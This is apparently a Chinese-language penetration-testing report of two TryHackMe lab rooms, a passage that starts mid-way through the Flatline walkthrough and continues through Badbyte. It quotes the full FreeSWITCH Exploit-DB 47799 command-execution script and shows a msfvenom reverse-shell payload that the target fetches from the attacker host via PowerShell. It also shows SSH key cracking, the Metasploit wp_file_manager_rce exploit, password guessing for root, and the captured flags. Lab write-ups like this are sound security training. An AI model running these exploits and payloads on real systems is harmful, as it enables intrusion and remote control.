8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 50.78 seconds
### 有趣的發現: Port 8021 - FreeSWITCH Event Socket
#### 搜尋 FreeSWITCH 漏洞
┌──(kali㉿kali)-[~]
└─$ searchsploit freeswitch
```
------------------------------------------- ---------------------------------
 Exploit Title                             |  Path
------------------------------------------- ---------------------------------
FreeSWITCH - Event Socket Command Executio | multiple/remote/47698.rb
FreeSWITCH 1.10.1 - Command Execution      | windows/remote/47799.txt
------------------------------------------- ---------------------------------
Shellcodes: No Results
```
發現的漏洞
FreeSWITCH - Event Socket Command Execution (47698.rb)FreeSWITCH - 事件通訊端命令執行  （47698.rb）
FreeSWITCH 1.10.1 - Command Execution (47799.txt)FreeSWITCH 1.10.1 - 命令執行  （47799.txt）
```
└─$ searchsploit -x 47698
```
```
  Exploit: FreeSWITCH - Event Socket Command Execution (Metasploit)
      URL: https://www.exploit-db.com/exploits/47698
     Path: /usr/share/exploitdb/exploits/multiple/remote/47698.rb
    Codes: N/A
 Verified: True
File Type: Ruby script, ASCII text

zsh: suspended  searchsploit -x 47698
```
```
┌──(kali㉿kali)-[~]
└─$ searchsploit -x 47799
```
```
  Exploit: FreeSWITCH 1.10.1 - Command Execution
      URL: https://www.exploit-db.com/exploits/47799
     Path: /usr/share/exploitdb/exploits/windows/remote/47799.txt
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable

```
#### 47799一個 Python 腳本。查看內容
```
┌──(kali㉿kali)-[~]
└─$ cat /usr/share/exploitdb/exploits/windows/remote/47799.txt
```
```
# Exploit Title: FreeSWITCH 1.10.1 - Command Execution
# Date: 2019-12-19
# Exploit Author: 1F98D
# Vendor Homepage: https://freeswitch.com/
# Software Link: https://files.freeswitch.org/windows/installer/x64/FreeSWITCH-1.10.1-Release-x64.msi
# Version: 1.10.1
# Tested on: Windows 10 (x64)
#
# FreeSWITCH listens on port 8021 by default and will accept and run commands sent to
# it after authenticating. By default commands are not accepted from remote hosts.
#
# -- Example --
# root@kali:~# ./freeswitch-exploit.py 192.168.1.100 whoami
# Authenticated
# Content-Type: api/response
# Content-Length: 20
#
# nt authority\system
#

#!/usr/bin/python3

from socket import *
import sys

if len(sys.argv) != 3:
    print('Missing arguments')
    print('Usage: freeswitch-exploit.py <target> <cmd>')
    sys.exit(1)

ADDRESS=sys.argv[1]
CMD=sys.argv[2]
PASSWORD='ClueCon' # default password for FreeSWITCH

s=socket(AF_INET, SOCK_STREAM)
s.connect((ADDRESS, 8021))

response = s.recv(1024)
if b'auth/request' in response:
    s.send(bytes('auth {}\n\n'.format(PASSWORD), 'utf8'))
    response = s.recv(1024)
    if b'+OK accepted' in response:
        print('Authenticated')
        s.send(bytes('api system {}\n\n'.format(CMD), 'utf8'))
        response = s.recv(8096).decode()
        print(response)
    else:
        print('Authentication failed')
        sys.exit(1)
else:
    print('Not prompted for authentication, likely not vulnerable')
    sys.exit(1)  
```
FreeSWITCH 預設密碼: ClueCon
預設監聽端口: 8021
認證後可執行系統命令
執行權限: NT AUTHORITY\SYSTEM
#### 執行 Exploit

```
┌──(kali㉿kali)-[~]
└─$ python3 47799.txt 10.201.35.233 whoami
```
```
Authenticated
Content-Type: api/response
Content-Length: 25

win-eom4pk0578n\nekrotic
```
漏洞利用成功
當前用戶: win-eom4pk0578n\nekrotic
#### 獲取 Reverse Shell
先探索系統
```
python3 47799.txt 10.201.35.233 "dir C:\Users"


```
```
Authenticated
Content-Type: api/response
Content-Length: 405

 Volume in drive C has no label.
 Volume Serial Number is 84FD-2CC9

 Directory of C:\Users

09/11/2021  07:28    <DIR>          .
09/11/2021  07:28    <DIR>          ..
09/11/2021  07:13    <DIR>          Administrator
09/11/2021  07:37    <DIR>          Nekrotic
09/11/2021  07:13    <DIR>          Public
               0 File(s)              0 bytes
               5 Dir(s)  50,124,259,328 bytes free


```
發現用戶 Nekrotic，找 flag
```
──(kali㉿kali)-[~]
└─$ python3 47799.txt 10.201.35.233 "dir C:\Users\Nekrotic\Desktop"
```
```
Authenticated
Content-Type: api/response
Content-Length: 374

 Volume in drive C has no label.
 Volume Serial Number is 84FD-2CC9

 Directory of C:\Users\Nekrotic\Desktop

09/11/2021  07:39    <DIR>          .
09/11/2021  07:39    <DIR>          ..
09/11/2021  07:39                38 root.txt
09/11/2021  07:39                38 user.txt
               2 File(s)             76 bytes
               2 Dir(s)  50,126,204,928 bytes free
```       
找到        
user.txt
root.txt
分別讀取
```
┌──(kali㉿kali)-[~]
└─$ python3 47799.txt 10.201.35.233 "type C:\Users\Nekrotic\Desktop\user.txt"
```
```
Authenticated
Content-Type: api/response
Content-Length: 38

THM{64bca0843d535fa73eecdc59d27cbe26} 
```
![alt text](image-7.png)
```
python3 47799.txt 10.201.35.233 "type C:\Users\Nekrotic\Desktop\root.txt"
```

![alt text](image-8.png)
嘗試存取 root.txt 失敗。用更穩定的方法獲取 reverse shell
生成payload
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.21.44.173 LPORT=4444 -f exe -o payload.exe
```
```
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of exe file: 7168 bytes
Saved as: shell.exe
```
```
┌──(kali㉿kali)-[~]
└─$ msfconsole
msf > use exploit/multi/handler
msf exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LHOST 10.21.44.173
msf exploit(multi/handler) > set LPORT 4444
msf exploit(multi/handler) > exploit
```
```
[*] Using configured payload generic/shell_reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
LHOST => 10.21.44.173
LPORT => 4444
[*] Started reverse TCP handler on 10.21.44.173:4444 
```
接者另外開一個terminal
```
cd /home/kali
看到shell.exe
┌──(kali㉿kali)-[~]
└─$ python3 -m http.server 8000

```
```
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...

```
這表示伺服器啟動成功，目標主機就能從Kali 下載這個檔案
再開一個終端
```
python3 47799.txt 10.201.35.233 "powershell Invoke-WebRequest -URI http://10.21.44.173:8000/payload.exe -OutFile C:\Users\Nekrotic\Desktop\payload.exe"
```
現在總共有三個終端機
![alt text](image-9.png)
Ps:這裡ip圖片可能跟文字敘述不同因為我從做好幾次機器ip可能不同。
```
python3 47799.txt 10.201.35.233 "C:\\Users\\Nekrotic\\Desktop\\payload.exe"
```
![alt text](image-12.png)
![alt text](image-10.png)
可以看到中間的終端機有session出現成功進入
![alt text](image-11.png)
meterpreter > cd ..
meterpreter > cd ..
meterpreter > cd Users
meterpreter > cd Nekrotic
meterpreter >cd Desktop
meterpreter > getsystem
meterpreter > getuid
meterpreter > cat root.txt
THM{8c8bc5558f0f3f8060d00ca231a9fb5e}
![alt text](image-14.png)
![alt text](image-15.png)
![alt text](image-16.png)
#### 兩個flag
![alt text](image-17.png)
不知道為什麼session在短時間會斷開，只能重複連線如圖，確實成功拿到兩個txt檔案~!
參考資料:
https://www.exploit-db.com/exploits/47799
https://medium.com/@RosanaFS/flatline-tryhackme-walkthrough-penetration-testing-60-points-ae97c1b3d772
https://infosecwriteups.com/flatline-tryhackme-walkthrough-complete-step-by-step-guide-to-root-4167180f1355
https://www.youtube.com/watch?v=BNpJf_utYaE
# 第三部分: Badbyte 房間滲透測試

## 1. 實驗背景

### 1.1 房間資訊
- **房間名稱**: Badbyte
- **參考資料**: 
  - TryHackMe Badbyte Room: https://tryhackme.com/room/badbyte
###　實驗過程
#### Nmap 掃描找出開放的服務
使用 Nmap 進行全面的端口掃描和服務識別:
**執行命令:**
```bash
nmap -sV -sC -p 22,30024 10.201.93.19
```
```輸出
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-07 01:51 EST
Nmap scan report for 10.201.93.19
Host is up (0.27s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 97:08:7c:83:c2:f2:2d:67:32:03:6a:54:09:5b:4d:86 (RSA)
|   256 c3:1f:e3:ee:58:07:84:93:2f:c0:09:93:e5:0e:e0:dd (ECDSA)
|_  256 4c:e6:93:88:50:25:bd:ff:43:3c:f3:f7:fe:e4:a8:7b (ED25519)
30024/tcp open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.21.44.173
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 ftp      ftp          1743 Mar 23  2021 id_rsa
|_-rw-r--r--    1 ftp      ftp            78 Mar 23  2021 note.txt
Service Info: OSs: Linux, Unix; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.51 seconds
                              
```
How many ports are open? → 2
What service is running on the lowest open port? → SSH
What non-standard port is open? → 30024
What service is running on the non-standard port? → FTP
#### 重要發現
FTP 允許匿名登入，因此用戶名和密碼都是 anonymous而且裡面有兩個重要文件：
id_rsa - SSH 私鑰（1743 bytes）
note.txt - 一個筆記文件（78 bytes）現在我們需要連接到 FTP 下載這些文件
#### Foothold  
```cmd
┌──(kali㉿kali)-[~]
└─$ ftp 10.201.93.19 30024
ftp> ls
ftp> get id_rsa
ftp> get note.txt
````
```
Connected to 10.201.93.19.
220 (vsFTPd 3.0.5)
Name (10.201.93.19:kali): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

229 Entering Extended Passive Mode (|||16758|)
150 Here comes the directory listing.
-rw-r--r--    1 ftp      ftp          1743 Mar 23  2021 id_rsa
-rw-r--r--    1 ftp      ftp            78 Mar 23  2021 note.txt
226 Directory send OK.

local: id_rsa remote: id_rsa
229 Entering Extended Passive Mode (|||30974|)
150 Opening BINARY mode data connection for id_rsa (1743 bytes).
100% |***********************************************************************************************************************************************************************************************|  1743       31.36 MiB/s    00:00 ETA
226 Transfer complete.
1743 bytes received in 00:00 (5.54 KiB/s)

local: note.txt remote: note.txt
229 Entering Extended Passive Mode (|||62729|)
150 Opening BINARY mode data connection for note.txt (78 bytes).
100% |***********************************************************************************************************************************************************************************************|    78       90.03 KiB/s    00:00 ETA
226 Transfer complete.
78 bytes received in 00:00 (0.25 KiB/s)
![alt text](image-18.png)
#### 步驟 1：先查看 note.txt 內容
```cmd
cat note.txt
```
I always forget my password. Just let me store an ssh key here.

- errorcauser
找到一個用戶名為errorcauser使用者
####　步驟 2：使用 ssh2john 將私鑰轉換為 hash
```cmd
locate ssh2john
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
```
/usr/bin/ssh2john
/usr/share/john/ssh2john.py
/usr/share/john/__pycache__/ssh2john.cpython-313.pyc
#### 步驟 3：使用 John the Ripper 破解
```cmd
john id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
```
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 1 for all loaded hashes
Cost 2 (iteration count) is 2 for all loaded hashes
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
cupcake          (id_rsa)     
1g 0:00:00:00 DONE (2025-11-07 02:31) 33.33g/s 20800p/s 20800c/s 20800C/s mariah..cheche
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
破解成功 密碼是：cupcake
#### 登入 SSH 
#### 設置私鑰權限
```cmd
chmod 600 id_rsa
```
#### 使用私鑰登入
```cmd
ssh -i id_rsa errorcauser@10.201.93.19
```       
當提示輸入 passphrase 時，輸入：cupcake         
![alt text](image-19.png)         
####　Port Forwarding　需要設置 SSH 端口轉發來訪問目標機器上的內部服務
```CMD
ssh -i id_rsa -D 1337 errorcauser@10.201.93.19
```
#### 設置 Proxychains
![alt text](image-20.png)
在KALI 
```CMD=
sudo nano /etc/proxychains4.conf
```
另外開一個terminal
```cmd
proxychains curl http://127.0.0.1
```
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1337  ...  127.0.0.1:80  ...  OK
已經確認：
Port 80 開放（通過 proxychains curl http://127.0.0.1 成功）
它運行的是 WordPress（需要 MySQL）
#### 查看 SSH 內運行的進程
```cmd
-bash-4.4$ for port in 80 3306; do (echo >/dev/tcp/127.0.0.1/$port) 2>/dev/null && echo "Port $port is open"; done
```
Port 80 is open
Port 3306 is open
####　建立本地端口轉發
```CMD
ssh -i id_rsa -L 8080:127.0.0.1:80 errorcauser@10.201.93.19　
```
這個終端開著
![alt text](image-21.png)

#### 使用 Nmap 掃描 WordPress 漏洞
在另一個終端執行
```CMD
nmap -p8080 --script http-wordpress-enum --script-args search-limit=2000 127.0.0.1
```
參數說明：
-p8080：掃描端口 8080（你本地轉發的端口）
--script http-wordpress-enum：
使用 Nmap 的 WordPress 枚舉腳本
這個腳本專門用來探測 WordPress 的：

主題（themes）
插件（plugins）
用戶（users）
版本信息
--script-args search-limit=2000：

設置搜尋限制為前 2000 個最常見的主題/插件
預設值較小，增加這個值可以找到更多插件

127.0.0.1：目標是本地（已通過 SSH 轉發到遠端的 80 端口）
發現了兩個插件：
duplicator 1.3.26
wp-file-manager 6.0
這兩個都是已知有漏洞的插件版本！
CVE-2020-11738
CVE-2020-25213
####  搜尋這些插件的漏洞
```CMD
msfconsole
```

然後在 msf 內搜尋：
```
search duplicator
search wp-file-manager
search wordpress file manager
```
找到可用的 exploit 了！
exploit/multi/http/wp_file_manager_rce  2020-09-09  normal  Yes
這個漏洞：

✅ 不需要認證（Unauthenticated）
✅ 遠程代碼執行（RCE）
✅ 有自動檢查功能（Check: Yes）
✅ 版本匹配（wp-file-manager 6.0 有漏洞）
####  使用這個 Exploit
```CMD
use exploit/multi/http/wp_file_manager_rce
show options
```
   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   COMMAND    upload           yes       elFinder commands used to exploit
                                         the vulnerability (Accepted: uploa
                                         d, mkfile+put)
   Proxies                     no        A proxy chain of format type:host:
                                         port[,type:host:port][...]. Suppor
                                         ted proxies: sapni, socks4, socks5
                                         , http, socks5h
   RHOSTS                      yes       The target host(s), see https://do
                                         cs.metasploit.com/docs/using-metas
                                         ploit/basics/using-metasploit.html
   RPORT      80               yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing con
                                         nections
   TARGETURI  /                yes       Base path to WordPress installatio
                                         n
   VHOST                       no        HTTP server virtual host


Payload options (php/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST                   yes       The listen address (an interface may b
                                     e specified)
   LPORT  4444             yes       The listen port


#### 設置參數
設置目標主機和端口

msf exploit(multi/http/wp_file_manager_rce) > set RHOSTS 127.0.0.1
RHOSTS => 127.0.0.1
msf exploit(multi/http/wp_file_manager_rce) > set LHOST 10.21.44.173
LHOST => 10.21.44.173
msf exploit(multi/http/wp_file_manager_rce) > set RPORT 8080
RPORT => 8080
![alt text](image-22.png)
run
#### 獲得 meterpreter shell 後，可以轉換為更穩定的 Python shell
```CMD
shell
script /dev/null -c bash
```
![alt text](image-23.png)
#### 現在我們可以透過導航到使用者的主目錄來讀取 使用者的標誌：
```
whoami
```
cth
得知使用者名稱為cth
```cmd
cd /home/cth
```
![alt text](image-24.png)
找到user.txt
cat user.txt 
![alt text](image-25.png)
THM{227906201d17d9c45aa93d0122ea1af7}
成功拿到flag1
#### 提權
跟據提示這項任務中：
發現用戶不小心把密碼留在了某個地方。管理層現在要求記錄SSH會話日誌。
猜猜用戶的新密碼。
取得root權限標誌。
```CMD
ls -la /var/log/
```
發現有一個可疑的文件
-rw-r--r--   1 cth       cth               1874 Mar 23  2021 bash.log 屬於 cth 用戶
```CMD
cat /var/log/bash.log
```
![alt text](image-26.png)
從這個日誌中觀察到
cth@badbyte:~$ G00dP@$sw0rd2020
```

用戶不小心把密碼 **`G00dP@$sw0rd2020`** 當作命令執行了！
---

## 🔐 但是...任務說要「猜測用戶的新密碼」

從日誌中還看到：
```
passwd
Changing password for cth.
Enter new UNIX password:
Retype new UNIX password:
passwd: password updated successfully
用戶修改了密碼！所以 G00dP@$sw0rd2020 是舊密碼。
根據密碼模式 G00dP@$$w0rd2020，新密碼可能是：
G00dP@$sw0rd2021
G00dP@$sw0rd2022
G00dP@$sw0rd2023
G00dP@$sw0rd2024
G00dP@$sw0rd2025
#### 嘗試切換到 root
sudo su
嘗試得知密碼是G00dP@$sw0rd2021
登陸成功取得 root 權限後，我們可以導航到 root.txt 檔案並取得 flag。
cat /root/root.txt
![alt text](image-27.png)
![alt text](image-28.png)
THM{ad485b44f63393b6a9225974909da5fa}
成功拿到兩個旗幟
THM{227906201d17d9c45aa93d0122ea1af7}
THM{ad485b44f63393b6a9225974909da5fa}


---
### 參考資料
https://tryhackme.com/room/badbyte
https://medium.com/@lidorrocah123/badbyte-ctf-walkthrough-tryhackme-0b76ccb13854
https://www.youtube.com/watch?v=mByJUx37do4
**報告完成日期**: 2025年11月7日  
**作者**: jj0908613073@gmail.com  
**OSID**: OS-61347103s